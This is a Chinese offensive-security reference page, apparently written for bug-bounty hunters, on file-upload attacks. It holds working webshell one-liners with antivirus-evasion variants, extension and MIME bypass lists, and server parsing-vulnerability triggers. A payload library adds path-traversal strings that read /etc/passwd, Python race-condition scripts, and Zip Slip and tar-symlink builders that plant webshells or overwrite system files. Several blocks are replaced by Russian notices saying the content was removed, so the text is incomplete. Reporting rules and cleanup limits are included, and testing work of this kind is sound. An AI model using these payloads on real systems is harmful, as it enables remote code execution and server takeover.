# 文件上传 (任意文件写入 / Webshell)

> 视角：黑盒，目标是上传可解析的文件 / 触发解析漏洞 / 拿 shell

## 1. 一句话说清

文件上传 = 把不可信的字节存到服务器 + 后端能解析它。
两层都得突破：(a) **绕过校验**，(b) **触发解析**。
SRC 价值：成功 = 直接 RCE，P0；失败 = 受限上传，P2/P3。

---

## 2. 高频入口点

### 2.1 上传点分布（前 50 案例统计）

| 类型 | 占比 | 路径特征 |
|------|------|---------|
| 富文本编辑器 | 42% | `/fckeditor/`、`/ewebeditor/`、`/ueditor/`、`/kindeditor/` |
| 头像 | 18% | `/upload/avatar/`、`/member/uploadfile/` |
| 附件 / 文档 | 15% | `/uploads/`、`/attachment/` |
| 后台功能 | 12% | `/admin/upload/`、`/system/upload/` |
| 业务 | 8% | `/apply/`、`/submit/`、`/import/` |
| 导入 | 5% | `/import/`、`/excelUpload/` |

### 2.2 编辑器路径速查

| 编辑器 | 测试路径 |
|--------|---------|
| FCKeditor | `/FCKeditor/editor/filemanager/browser/default/connectors/test.html` |
| FCKeditor | `/FCKeditor/editor/filemanager/browser/default/browser.html` |
| FCKeditor | `/FCKeditor/editor/filemanager/connectors/jsp/connector?Command=GetFoldersAndFiles&Type=&CurrentFolder=/` |
| eWebEditor | `/ewebeditor/admin/default.jsp` |
| eWebEditor | `/eWebEditor/admin/Login.aspx` |
| UEditor | `/ueditor/controller.jsp?action=config` |
| UEditor | `/ueditor/php/controller.php?action=config` |
| KindEditor | `/kindeditor/php/file_manager_json.php` |
| CKEditor | `/ckfinder/userfiles/files/` |
| TinyMCE | `/plugins/imagemanager/upload.php` |

### 2.3 高危 CMS 路径

| CMS / 系统 | 上传路径 | 条件 |
|-----------|---------|------|
| 万户 OA ezOffice | `/defaultroot/dragpage/upload.jsp` | 截断绕过 |
| 用友协作 | `/oaerp/ui/sync/excelUpload.jsp` | 绕过 JS |
| 金蝶 GSiS | `/kdgs/core/upload/upload.jsp` | 注册用户 |
| Finecms | `/member/controllers/Account.php` | 注册用户 + 竞态 |
| PHPEMS | `/app/document/api.php` | 无后缀检测 |

---

## 3. 探测手法

### 3.1 客户端 JS 校验绕过

[Блок с загрузкой или установкой удалён.]

### 3.2 扩展名绕过快表

| 技巧 | PHP | ASP/X | JSP |
|------|-----|-------|-----|
| 大小写 | `.Php`、`.pHp` | `.Asp`、`.aSp` | `.Jsp` |
| 双写 | `.pphphp` | `.asaspp` | `.jsjspp` |
| 特殊后缀 | `.php3`、`.php5`、`.phtml`、`.phar`、`.pht` | `.asa`、`.cer`、`.cdx`、`.aspx` | `.jspx`、`.jspa`、`.jspi`、`.jsw` |
| 空格 / 点 | `.php ` 或 `.php.` | `.asp ` | `.jsp.` |
| `::$DATA` | - | `.asp::$DATA` | - |
| `%00` 截断 | `.php%00.jpg` | `.asp%00.jpg` | `.jsp%00.jpg` |
| `;` 截断 | - | `.asp;.jpg`（IIS6） | - |
| `/` 截断 | - | `.asp/.jpg` | - |

### 3.3 Content-Type 修改

```
原始: application/octet-stream
改成: image/jpeg / image/png / image/gif / application/pdf
```

抓包改 `multipart/form-data` 中的 `Content-Type:` 行。

### 3.4 文件头 / 内容绕过

```bash
# 图片马（GIF）
echo -ne "GIF89a\n<?php @eval(\$_POST['c']);?>" > shell.gif
mv shell.gif shell.php

# 图片马（PNG，二进制头 + 注释段藏 PHP）
copy /b real.png + shell.php fake.png   # Windows
cat real.jpg shell.php > fake.jpg        # Linux

# EXIF 注入（GIMP 编辑 EXIF Comment）
exiftool -Comment="<?php system(\$_GET['cmd']);?>" image.jpg
```

### 3.5 Webshell 内容免杀

| 类型 | 示例 |
|------|------|
| **PHP 变量函数** | `<?php $a='ass'.'ert'; $a($_POST['c']);?>` |
| **PHP 回调** | `<?php array_map('assert', $_POST);?>` |
| **PHP 动态构造** | `<?php $f = create_function('', $_POST['x']); $f();?>` |
| **PHP eval 替代** | `preg_replace('/.*/e', $_POST['c'], '');`（PHP < 7） |
| **JSP** | `<%Runtime.getRuntime().exec(request.getParameter("c"));%>` |
| **JSPX** | XML 格式，WAF 检测 `.jsp` 时漏掉 |
| **ASP** | `<%execute(request("c"))%>` |
| **ASPX** | `<%@ Page Language="C#"%><%System.Diagnostics.Process.Start(...)%>` |

### 3.6 解析漏洞触发

| 服务器 | 漏洞 | Payload |
|--------|------|---------|
| **IIS 6.0 目录** | `/shell.asp/1.jpg` → 当 ASP | 上传到 `/shell.asp/` 文件夹 |
| **IIS 6.0 文件** | `shell.asp;.jpg` → 当 ASP | 直接命名 |
| **IIS 7.x** | `shell.jpg/.php` → 当 PHP（fix_pathinfo=1） | URL 拼接 |
| **Apache 多后缀** | `shell.php.xxx` → 当 PHP（从右向左找） | 命名为 `shell.php.xxx` |
| **Apache .htaccess** | `AddType application/x-httpd-php .jpg` | 上传 .htaccess 后再传 .jpg |
| **Apache CVE-2017-15715** | `shell.php\x0a` → 当 PHP | 文件名末加 `\n` |
| **Nginx fix_pathinfo** | `shell.jpg/x.php` → 当 PHP | URL 路径拼接 |
| **Nginx CVE-2013-4547** | `shell.jpg \0.php` | 空字节 |
| **Tomcat CVE-2017-12615** | PUT `/shell.jsp/` | PUT 方法 |

### 3.7 路径获取 / 命名规则

| 方式 | 描述 |
|------|------|
| 响应直接返回 | `{"url":"/uploads/2024/abc.jpg"}` |
| 预览功能 | 上传后页面显示 / 编辑器预览 |
| 编辑器目录遍历 | `?Command=GetFoldersAndFiles&CurrentFolder=/../` |
| 时间戳爆破 | `20140829221136jsp.jsp`，秒级偏差 ±60s |
| 配合 .git 泄露 | 反推命名规则代码 |

---

## 4. Bypass 矩阵

| 防护 | 绕过 |
|------|------|
| 客户端 JS | 禁 JS / 抓包改包 |
| 黑名单后缀 | 大小写、双写、特殊后缀 |
| 白名单 | `%00`（旧）、解析漏洞、`.jsp/x.jsp.png` |
| Content-Type | 改 `image/jpeg` |
| 文件头 | `GIF89a` 头 + 脚本 |
| 内容静态扫描 | 变量函数 / 编码 / 拼接 |
| 大小限制 | Chunked / 分片上传 |
| 二次渲染 | EXIF / IDAT / GIF 注释段 / PNG tEXt |
| 上传后路径不返回 | 编辑器遍历 / 时间戳爆破 / 配合源码泄露 |
| 删除时间窗 | 竞态：多线程上传 + 立即访问（Finecms 漏洞） |
| 非脚本目录 | `filename=../../webroot/shell.php` 路径穿越 |

---

## 5. 利用提权 / 横向

```
上传 webshell.jsp / shell.php
  → 访问 /uploads/shell.php?c=id
  → 反弹 shell（SRC 不要做）
  → 提权（不要做）
  → 横向（不要做）

→ SRC 报告时停在"shell.php?c=id 返回 uid=..."
  写入文件命名为 poc-{date}-{nick}.jsp，立即在报告里说明"已请清理"
```

---

## 6. 真实案例指纹

| 案例 ID | 关键技术 | 目标 |
|--------|---------|------|
| wooyun-2015-0108457 | HTTP Response 修改绕过 | 交通系统 |
| wooyun-2015-0135258 | FCKeditor 编辑器漏洞 | 公共交通 |
| wooyun-2016-0167456 | `%00` 截断 | 金融系统 |
| wooyun-2014-064031 | 万户 OA 截断绕过 | 万户 ezOffice |
| wooyun-2015-090186 | eWebEditor | 政府采购 |
| wooyun-2014-063369 | Finecms 竞争条件 | Finecms |
| wooyun-2015-0126541 | 万户 ezOffice 架构分析 | 万户 |
| wooyun-2015-0149146 | JSPX 绕过 | 保险系统 |
| wooyun-2015-0158311 | Nginx 解析漏洞 | 门户网站 |
| wooyun-2016-0212792 | 扩展名绕过 | 运营商 |

通用指纹：

- 上传响应含 `path`、`url`、`filename` 字段 → 路径已知
- 站点 `/uploads/`、`/upload/`、`/files/` 直接可访问目录列表 → 浏览
- IIS 6.0 + `.asp;.jpg` → 经典解析漏洞
- Apache + 上传 .htaccess 不被禁 → 改解析规则
- Nginx + URL `x.jpg/y.php` 返回 200 → fix_pathinfo

---

## 7. 复现 / 证据要点

### 7.1 报告必备

1. **上传请求包**（含完整 multipart）
2. **上传响应**（含返回的文件 URL，如有）
3. **访问 webshell 的请求 + 响应**（证明可执行）
4. **执行命令的输出**（`id`，脱敏内网信息）
5. **修复后请清理 PoC 文件**的提示

### 7.2 报告 PoC 模板

```http
POST /upload.jsp HTTP/1.1
Host: target.com
Content-Type: multipart/form-data; boundary=xxx

--xxx
Content-Disposition: form-data; name="file"; filename="poc-2025-05-09.jsp"
Content-Type: image/jpeg

<%out.println(Runtime.getRuntime().exec("id").getInputStream());%>
--xxx--

# 响应
{"url":"/uploads/20250509142312poc-2025-05-09.jsp"}

# 验证
GET /uploads/20250509142312poc-2025-05-09.jsp
→ uid=1001(tomcat) gid=1001(tomcat)
```

### 7.3 CVSS

```
未授权任意文件上传 → RCE  CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H = 9.8
认证后任意文件上传 → RCE  CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H = 8.8
受限上传（仅前缀绕过） CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:L/A:N = 6.5
```

### 7.4 影响段

```
通过 /upload.jsp 接口，攻击者可绕过扩展名校验上传 .jsp 文件，
配合 Tomcat 默认解析行为获得 RCE。攻击者可：
1. 读取 web 应用源码、数据库连接配置；
2. 横向至内网（应用服务器通常可访问 DB / Redis）；
3. 在不修复情况下持久化驻留。

测试时上传文件名 poc-2025-05-09.jsp，命令仅执行 id，
请贵方在确认漏洞后删除 /uploads/20250509142312poc-2025-05-09.jsp。
```

---

## 相关 MCP 工具

实战中可调用 jshookmcp 完成自动化。**默认 `search` profile 未预加载工具,调用前先用 `mcp__jshook__activate_tools <工具名>` 激活**(详见 [`../tools/mcp-jshook.md`](../tools/mcp-jshook.md) §推荐 profile)。

| 工具 | 域 | 调用时机 |
|---|---|---|
| `mcp__jshook__binary_encode` + `mcp__jshook__binary_decode` | encoding | 构造 polyglot(图片头+脚本尾)/ base64 / hex 转换 |
| `mcp__jshook__ast_transform_apply` + `mcp__jshook__ast_transform_preview` | transform | 修改 magic byte / 改 polyglot 结构 / 改 MIME 嵌入语义 |
| `mcp__jshook__http_plain_request` | network | 自定义 multipart 边界 / 改 Content-Disposition 头绕过过滤 |
| `mcp__jshook__network_replay_request` | network | 重放上传请求并改 filename / Content-Type |
| `mcp__jshook__protobuf_decode_raw` | encoding | 上传响应是 protobuf 时盲解元数据 |

完整映射:[`../tools/mcp-jshook.md`](../tools/mcp-jshook.md)

## 8. 不要做的事

- **禁**：上传真正的 webshell（带后门、加密通道）。**只用最简单的 jsp/php**：`<%=Runtime.getRuntime().exec("id").getInputStream()%>`。
- **禁**：上传后做提权、横向、植入持久化。
- **禁**：上传可被他人误访问的内容（钓鱼页、外链脚本）。
- **禁**：留下 webshell 不清理。报告里**主动**告知文件路径并请求删除。
- **禁**：测试覆盖现有合法文件（如 `index.jsp`）——可能影响业务。
- **限**：测试上传 1–3 个 PoC 文件即停，不批量上传。
- **报告中**：写明"PoC 文件名为 X，请贵方修复后删除"。

## H1 真实案例

_共 8 份 HackerOne 已披露 High/Critical 报告命中本类，按 (赏金 + 投票×100) 排序取 Top 12_

| Severity | $ | 程序 | 标题（点击看原报告） | 摘要 |
|---|--:|---|---|---|
| High | 1500 usd | Slack | [Tricking the "Create snippet" feature into displaying the wrong filetype can lead to RCE on Slack…](https://hackerone.com/reports/833080) | Tricking the "Create snippet" feature into displaying the wrong filetype can lead to RCE on Slack users |
| Critical | 5000 usd | Aiven Ltd | [[Kafka Connect] [JdbcSinkConnector][HttpSinkConnector] RCE by leveraging file upload via SQLite J…](https://hackerone.com/reports/1547877) | Summary: The Aiven JDBC sink includes the SQLite JDBC Driver. This JDBC driver can be used to upload SQLite database files onto… |
| Critical | — | Mars | [Unrestricted File Upload at ██████████](https://hackerone.com/reports/2357778) | Unrestricted File Upload at ██████████ |
| High | 4660 usd | Internet Bug Bounty | [Cargo not respecting umask when extracting crate archives](https://hackerone.com/reports/2094785) | Cargo did not properly protect files in the cargo registry. When an archive contained files which were marked as globally write… |
| High | — | U.S. Dept Of Defense | [Unrestricted File Upload Leads to XSS & Potential RCE](https://hackerone.com/reports/900179) | Summary:** Unrestricted file upload at████████/request?openform. When the user wants to upload a file the app allows the user t… |
| High | — | WordPress | [[Buddypress] Arbitrary File Deletion through bp_avatar_set](https://hackerone.com/reports/183568) | Hi, The bp_avatar_set action in BuddyPress when cropping avatars allows an attacker to arbitrarily delete a file the webserver … |
| High | — | Node.js third-party modules | [Arbitrary File Write Through Archive Extraction](https://hackerone.com/reports/362118) | I would like to report arbitrary file write vulnerability in adm-zip module It allows attackers to write arbitrary files when a… |
| High | — | U.S. Dept Of Defense | [Stored XSS on ████████helpdesk](https://hackerone.com/reports/901799) | Stored XSS on ████████helpdesk |

**命中本类的 weakness 分布：**

- Unrestricted Upload of File with Dangerous Type：5 条
- Uncategorized → 手工归类：3 条


## Payload 库

_7 个结构化 web payload，含完整攻击链 + WAF/EDR 绕过变体_

### 文件上传绕过  `file-upload-bypass`
文件上传限制绕过技术
子类：**文件上传** · tags: `upload` `bypass` `webshell`

**前置条件：** 目标存在文件上传功能；存在上传限制

**攻击链：**

**1. 扩展名绕过**
_扩展名绕过(含大小写、双后缀)_
```
shell.php.jpg
shell.php%00.jpg
shell.phtml
shell.php5
shell.phar
shell.PhP
```

**2. Content-Type**
_修改Content-Type_
```
Content-Type: image/jpeg
Content-Type: image/png
```

**3. 图片马**  _[windows]_
_图片马制作_
```
copy normal.jpg/b + shell.php/a webshell.jpg
```

**4. 空格绕过**  _[windows]_
_文件名末尾空格_
```
# 空格/空字符绕过后缀检测:
# 1. 文件名末尾加空格(Windows特性，保存时自动去除):
filename="shell.php "

# 2. %20编码空格:
Content-Disposition: form-data; name="file"; filename="shell.php%20"

# 3. 空字节截断(PHP<5.3.4):
filename="shell.php%00.jpg"
filename="shell.php .jpg"

# 4. 制表符注入:
filename="shell.php%09.jpg"

# Burp中操作: 拦截上传请求 → 在filename中的.php后手动添加空格/空字节
```

**5. 点号绕过**  _[windows]_
_文件名末尾点号_
[Блок с загрузкой или установкой удалён.]

**6. NTFS流**  _[windows]_
_NTFS ADS绕过_
[Блок с загрузкой или установкой удалён.]

**7. 双写绕过**
_双写扩展名_
[Блок с загрузкой или установкой удалён.]

**WAF/EDR 绕过变体：**

**1. 双扩展名与NTFS数据流绕过**
_利用双扩展名欺骗文件类型检测，Windows NTFS备用数据流(::$DATA)绕过扩展名检查，特殊字符(空格、点号、空字节)截断文件名_
```
# 双扩展名:
shell.php.jpg
shell.jpg.php
shell.php.test
shell.php%00.jpg

# NTFS备用数据流(Windows):
shell.php::$DATA
shell.php::$DATA.jpg
shell.asp;.jpg

# 特殊字符:
shell.php%20
shell.php.
shell.php....
shell.php .jpg
```

**2. Content-Disposition操纵与分块上传**
_通过Content-Disposition头的filename编码变体、分块传输编码(Chunked)绕过WAF流检测，利用PHP包装器协议访问压缩包内的恶意文件_
```
# Content-Disposition字段名包裹绕过:
Content-Disposition: form-data; name="file"; filename="shell.php"
Content-Disposition: form-data; name="file"; filename*=UTF-8''shell.php
Content-Disposition: form-data; name="file"; filename="shell.php"

# 分块传输编码:
Transfer-Encoding: chunked

# PHP Wrapper上传:
zip://uploads/avatar.jpg%23shell
phar://uploads/avatar.jpg/shell.php

# 竞态条件:
# 上传后立即在文件被删除前访问
```

---

[Инструкция с загрузкой или установкой удалена.]
[Инструкция с загрузкой или установкой удалена.]
[Инструкция с загрузкой или установкой удалена.]

[Инструкция с загрузкой или установкой удалена.]

**攻击链：**

[Инструкция с загрузкой или установкой удалена.]
[Инструкция с загрузкой или установкой удалена.]
[Блок с загрузкой или установкой удалён.]

[Инструкция с загрузкой или установкой удалена.]
_利用路径遍历序列读取Web根目录以外的敏感系统和应用配置文件_
[Блок с загрузкой или установкой удалён.]

[Инструкция с загрузкой или установкой удалена.]
[Инструкция с загрузкой или установкой удалена.]
[Блок с загрузкой или установкой удалён.]

**4. 自动化批量敏感文件探测**  _[linux]_
[Инструкция с загрузкой или установкой удалена.]
[Блок с загрузкой или установкой удалён.]

**WAF/EDR 绕过变体：**

**1. 双重URL编码绕过**
_利用双重URL编码、Unicode超长编码等绕过WAF对路径遍历字符的检测_
```
# 双重编码../
?file=%252e%252e%252f%252e%252e%252fetc%252fpasswd
?file=%252e%252e%255cetc%255cpasswd

# Unicode编码变体
?file=..%c0%af..%c0%afetc/passwd
?file=..%ef%bc%8f..%ef%bc%8fetc/passwd

# 混合编码
?file=..%2f..%2f..%2fetc%2fpasswd
?file=....//....//etc/passwd
```

**2. 参数名替换与路径操控**
_尝试不同的文件参数名和URL协议wrapper绕过WAF规则_
[Блок с загрузкой или установкой удалён.]

**3. 空字节截断与后缀绕过**
_利用空字节截断、路径长度限制和特殊字符混淆绕过文件路径检查_
```
# 空字节截断（PHP < 5.3.4）
?file=../../etc/passwd%00
?file=../../etc/passwd%00.jpg

# 路径截断（Windows长路径）
?file=../../etc/passwd..............................................................

# 点斜杠混淆
?file=....//....//....//etc/passwd
?file=..;/..;/..;/etc/passwd
?file=..\..\..\etc\passwd
```

---

### 条件竞争  `file-competition`
利用文件上传/处理过程中的竞态条件(Race Condition)，在安全检查与文件使用之间的时间窗口内执行恶意操作
子类：**Race Condition** · tags: `race-condition` `file-upload`

**前置条件：** 目标存在文件上传功能；服务端先上传后检查的处理流程；可以高并发访问上传的文件；了解临时文件存储路径

**攻击链：**

**1. 识别竞态条件窗口**  _[linux]_
_分析文件上传的处理流程，识别安全检查前后的时间窗口_
[Блок с загрузкой или установкой удалён.]

**2. 竞态条件利用 - 上传与访问并发**  _[linux]_
_在上传后安全检查删除之前的时间窗口内访问执行恶意文件_
[Блок с загрузкой или установкой удалён.]

**3. Python并发竞态利用脚本**
_多线程并发上传与访问，提高竞态条件利用成功率_
[Блок с загрузкой или установкой удалён.]

**4. .htaccess竞态写入**  _[linux]_
_利用.htaccess的竞态上传使Apache将图片文件按PHP解析执行_
[Блок с загрузкой или установкой удалён.]

**WAF/EDR 绕过变体：**

**1. 并发上传竞态利用**
_通过大量并发请求在文件检查与删除之间的时间窗口访问已上传的文件_
[Блок с загрузкой или установкой удалён.]

**2. .htaccess竞态覆盖**
_利用竞态条件在检查间隙写入.htaccess使图片文件被解析为PHP_
```
# 竞态条件上传.htaccess
import threading, requests

def upload_htaccess():
    files = {'file': ('.htaccess', 'AddType application/x-httpd-php .jpg', 'text/plain')}
    requests.post('http://target/upload', files=files)

def upload_payload():
    files = {'file': ('test.jpg', '<?php echo "security_check"; ?>', 'image/jpeg')}
    requests.post('http://target/upload', files=files)

for i in range(50):
    t1 = threading.Thread(target=upload_htaccess)
    t2 = threading.Thread(target=upload_payload)
    t1.start(); t2.start()
```

**3. 分块上传时间窗口**
_通过分块传输编码（chunked）延长服务器处理时间，增大竞态利用窗口_
```
# 利用分块传输延长上传时间窗口
import socket, time

sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
sock.connect(('target', 80))

headers = (
    "POST /upload HTTP/1.1\r\n"
    "Host: target\r\n"
    "Transfer-Encoding: chunked\r\n"
    "Content-Type: multipart/form-data; boundary=abc\r\n\r\n"
)
sock.send(headers.encode())

# 缓慢发送分块数据，延长文件存在时间
chunks = ["5\r\nhello\r\n", "5\r\nworld\r\n", "0\r\n\r\n"]
for chunk in chunks:
    sock.send(chunk.encode())
    time.sleep(0.5)
```

---

### 路径遍历  `file-traversal`
利用路径遍历(../)序列突破文件访问的目录限制，读取或写入Web根目录以外的任意文件
子类：**Traversal** · tags: `traversal` `file`

**前置条件：** 目标存在文件读取/包含功能；文件路径参数可控；服务端路径过滤不严格

**攻击链：**

**1. 基础路径遍历测试**  _[linux]_
_测试基本路径遍历和所需的目录跳转深度_
[Блок с загрузкой или установкой удалён.]

**2. 编码绕过路径过滤**
_使用多种编码方式绕过路径遍历的过滤机制_
[Блок с загрузкой или установкой удалён.]

**3. Windows特有路径遍历**  _[windows]_
_Windows环境下的特有路径遍历手法和敏感文件_
[Блок с загрузкой или установкой удалён.]

**4. LFI到RCE升级**  _[linux]_
_将文件包含(LFI)升级为远程代码执行(RCE)_
[Блок с загрузкой или установкой удалён.]

**WAF/EDR 绕过变体：**

**1. 编码绕过路径过滤**
_通过双重URL编码、Unicode超长编码、UTF-8非标准编码绕过WAF的路径检测规则_
```
# 双重URL编码
..%252f..%252f..%252fetc%252fpasswd

# Unicode/UTF-8超长编码
..%c0%af..%c0%afetc/passwd
..%e0%80%af..%e0%80%afetc/passwd

# 16位Unicode编码
..%u002f..%u002fetc/passwd
..%u2215..%u2215etc/passwd

# URL编码混合
%2e%2e/%2e%2e/%2e%2e/etc/passwd
%2e%2e%5c%2e%2e%5cetc%5cpasswd
```

**2. 路径规范化差异利用**
_利用不同中间件（IIS/Apache/Nginx/Tomcat）对路径解析的差异绕过安全限制_
```
# 反斜杠替代（IIS/Windows）
..\..\..\etc\passwd
..\\..\\..\\windows\\win.ini

# 点斜杠变体
....//....//....//etc/passwd
..;/..;/..;/etc/passwd
..%00/..%00/etc/passwd

# Java/Tomcat特殊处理
/..;/..;/..;/etc/passwd
/.;/../.;/../etc/passwd

# Nginx路径折叠
/static/../../../etc/passwd
/images/..%2f..%2f..%2fetc/passwd
```

**3. 空字节与路径截断绕过**
_利用空字节注入、文件系统路径长度限制和Windows特殊文件名处理机制绕过_
```
# 空字节截断
../../etc/passwd%00.png
../../etc/passwd\x00.jpg

# Windows短文件名
..\..\..\WINDOW~1\system32\drivers\etc\hosts

# 超长路径截断（PHP < 5.3）
../../etc/passwd/./././././././././././././././././././././././././././././././././././././././././././././././././././././././././././././././././././

# 点空格点截断（Windows）
../../windows/win.ini. . .
```

---

### Zip Slip  `file-zip-slip`
利用恶意构造的压缩包文件(ZIP/TAR)中的路径遍历实现任意文件写入，覆盖服务器上的关键文件或写入Webshell
子类：**Zip** · tags: `zip-slip` `file` `rce`

**前置条件：** 目标存在ZIP/TAR文件上传并自动解压功能；解压库未对文件名中的路径遍历进行过滤；了解Web根目录或其他关键目录的路径

**攻击链：**

**1. 探测ZIP上传和解压功能**  _[linux]_
_识别目标的ZIP上传解压功能和文件存储路径_
[Блок с загрузкой или установкой удалён.]

**2. 构造Zip Slip恶意压缩包**
_使用Python创建包含路径遍历文件名的恶意ZIP压缩包_
[Блок с загрузкой или установкой удалён.]

**3. 上传并验证Zip Slip**  _[linux]_
_上传恶意ZIP并验证是否成功写入Webshell_
[Блок с загрузкой или установкой удалён.]

**4. TAR包Zip Slip变体**
_使用TAR包实现Zip Slip，包括符号链接攻击变体_
```
# 构造恶意TAR包:
import tarfile
import io

with tarfile.open("evil.tar.gz", "w:gz") as tar:
    # 添加恶意文件
    content = b"<?php system($_GET['cmd']); ?>"
    info = tarfile.TarInfo(name="../../../var/www/html/test_t.php")
    info.size = len(content)
    tar.addfile(info, io.BytesIO(content))

# 使用符号链接攻击:
import tarfile
with tarfile.open("evil_symlink.tar.gz", "w:gz") as tar:
    # 创建指向/etc/passwd的符号链接
    info = tarfile.TarInfo(name="link_to_passwd")
    info.type = tarfile.SYMTYPE
    info.linkname = "/etc/passwd"
    tar.addfile(info)
    # 然后通过"link_to_passwd"覆盖目标文件
    content = b"root:x:0:0:root:/root:/bin/bash"
    info2 = tarfile.TarInfo(name="link_to_passwd")
    info2.size = len(content)
    tar.addfile(info2, io.BytesIO(content))
```

**WAF/EDR 绕过变体：**

**1. 替代压缩格式绕过**
_使用tar/7z/cpio等替代压缩格式，WAF可能仅检测zip格式的路径遍历_
```
# 使用tar格式（可能未被检测）
import tarfile, io
with tarfile.open('test.tar.gz', 'w:gz') as tar:
    info = tarfile.TarInfo(name='../../../tmp/test.txt')
    info.size = 14
    tar.addfile(info, io.BytesIO(b'security_check'))

# 使用7z格式
7z a test.7z ../../../tmp/test.txt

# 使用cpio格式
echo "../../../tmp/test.txt" | cpio -o > test.cpio
```

**2. 符号链接攻击**
_压缩包内嵌入符号链接指向敏感文件，解压后通过符号链接读取目标文件_
```
# 创建包含符号链接的压缩包
import zipfile, os

# 方法1: tar符号链接
import tarfile
with tarfile.open('symlink.tar.gz', 'w:gz') as tar:
    info = tarfile.TarInfo(name='link')
    info.type = tarfile.SYMTYPE
    info.linkname = '/etc/passwd'
    tar.addfile(info)

# 方法2: zip中嵌入符号链接（Linux）
os.symlink('/etc/passwd', '/tmp/link')
with zipfile.ZipFile('symlink.zip', 'w') as zf:
    zf.write('/tmp/link', 'link')
```

**3. 文件名编码混淆**
_通过修改压缩包内文件名的编码方式（UTF-8/GBK/反斜杠）绕过解压时的路径检查_
```
# Unicode文件名混淆
import zipfile, io, struct

with zipfile.ZipFile('encoded.zip', 'w') as zf:
    # 使用反斜杠（Windows路径分隔符）
    zf.writestr('..\\..\\..\\tmp\\test.txt', 'security_check')

# 手工构造zip（修改中央目录文件名）
# 使用UTF-8编码的路径遍历字符
with open('crafted.zip', 'rb') as f:
    data = bytearray(f.read())
    # 替换文件名中的编码字符
    # ../变为 %2e%2e%2f 的原始字节
```

---

### MIME类型绕过  `file-mime`
通过伪造MIME类型(Content-Type)绕过文件上传的类型检查，上传恶意可执行文件
子类：**MIME** · tags: `mime` `bypass`

**前置条件：** 目标存在文件上传功能；服务端仅通过Content-Type判断文件类型；了解目标允许的MIME类型

**攻击链：**

**1. 探测文件类型检查机制**  _[linux]_
_通过对比测试判断服务端使用的文件类型验证方式_
[Блок с загрузкой или установкой удалён.]

**2. MIME类型伪造上传Webshell**  _[linux]_
_使用MIME伪造结合各种文件名技巧上传可执行文件_
[Блок с загрузкой или установкой удалён.]

**3. Magic Bytes伪造**  _[linux]_
_在恶意文件前面添加合法的Magic Bytes文件头绕过内容检查_
[Блок с загрузкой или установкой удалён.]

**4. 验证上传结果**
_确认上传文件路径并验证Webshell可执行_
[Блок с загрузкой или установкой удалён.]

**WAF/EDR 绕过变体：**

**1. Polyglot文件绕过**
_创建同时满足图片格式魔术字节和PHP解析的Polyglot文件，绕过文件类型检测_
```
# GIF+PHP Polyglot
GIF89a<?php echo "security_check"; ?>

# PNG+PHP Polyglot（使用exiftool注入）
exiftool -Comment='<?php echo "security_check"; ?>' test.png
mv test.png test.php.png

# JPEG Polyglot
exiftool -DocumentName='<?php echo "security_check"; ?>' test.jpg

# BMP+PHP
python3 -c "import struct; open('poly.php.bmp','wb').write(b'BM'+struct.pack('<I',54)+b'\x00'*46+b'<?php echo \"security_check\"; ?>')"
```

**2. Content-Type边界操控**
_利用多重Content-Type头、boundary混淆和MIME大小写差异绕过WAF文件类型检查_
```
# 多个Content-Type头
POST /upload HTTP/1.1
Content-Type: image/jpeg
Content-Type: application/x-php

# boundary混淆
Content-Type: multipart/form-data; boundary=abc; boundary=xyz

# 大小写混淆MIME类型
Content-Type: Image/JPEG
Content-Type: image/JPEG; charset=utf-8

# 添加额外参数
Content-Type: image/jpeg; name="test.php"
```

**3. EXIF元数据注入payload**
_将payload注入图片的EXIF/XMP/ICC元数据字段，配合文件包含漏洞执行代码_
```
# EXIF Comment注入
exiftool -Comment='<?php system("id"); ?>' photo.jpg

# XMP元数据注入
exiftool -XMP-dc:Description='<script>alert(1)</script>' photo.jpg

# ICC Profile注入
exiftool -ICC_Profile:ProfileDescription='<?php echo "security_check"; ?>' photo.jpg

# 上传后配合文件包含利用
# http://target/include.php?file=uploads/photo.jpg
```

---

### 空字节截断  `file-null-byte`
利用空字节(%00/\x00)截断文件名的扩展名验证，绕过文件上传白名单限制
子类：**Null Byte** · tags: `null-byte` `bypass`

**前置条件：** 目标使用白名单验证文件扩展名；后端语言或库受空字节截断影响(PHP<5.3.4, Java旧版本)；服务端在路径拼接中存在截断点

**攻击链：**

**1. 空字节截断原理与环境检测**
_检测目标环境是否可能受空字节截断影响_
[Блок с загрузкой или установкой удалён.]

**2. 文件上传空字节截断**
_在文件名中注入空字节截断扩展名验证_
[Блок с загрузкой или установкой удалён.]

**3. 文件包含空字节截断**  _[linux]_
_在文件包含场景中利用空字节截断服务端拼接的后缀_
[Блок с загрузкой или установкой удалён.]

**4. 现代替代方案(PHP>=5.3.4)**
_在PHP 5.3.4+无法使用空字节截断时的替代绕过方案_
[Блок с загрузкой или установкой удалён.]

**WAF/EDR 绕过变体：**

**1. 路径长度截断**
_利用文件系统路径最大长度限制，超长路径导致后缀被截断_
```
# PHP路径长度截断（PHP < 5.3, 超过4096字符）
../../etc/passwd/././././././././././././././././././././././././././././././././././././././././././././././././././././././././././././././././././././././././.

# 超长扩展名截断
test.php.aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa

# 点号截断（Windows MAX_PATH=260）
test.php...........................................................................
```

**2. Windows特殊文件名技巧**
_利用Windows NTFS文件系统特性（ADS流/短文件名/特殊字符处理）绕过扩展名检测_
```
# 点空格点截断（Windows NTFS）
test.php. . . .
test.php::$DATA
test.php::$DATA.jpg

# ADS流隐藏扩展名
test.php::$INDEX_ALLOCATION
test.asp;.jpg
test.asp%00.jpg

# Windows短文件名（8.3格式）
TESTPH~1.PHP
SHELL~1.PHP
```

**3. 替代空字节表示**
_使用不同编码方式表示空字节或终止符，绕过WAF对%00的检测规则_
```
# 不同编码的空字节
test.php%00.jpg
test.php\x00.jpg
test.php\0.jpg
test.php\u0000.jpg

# URL编码变体
test.php%2500.jpg   # 双重编码空字节
test.php%u0000.jpg  # UTF-16空字节

# 特殊终止符
test.php%0d.jpg     # 回车符
test.php%0a.jpg     # 换行符
test.php%1a.jpg     # EOF标记
```

---
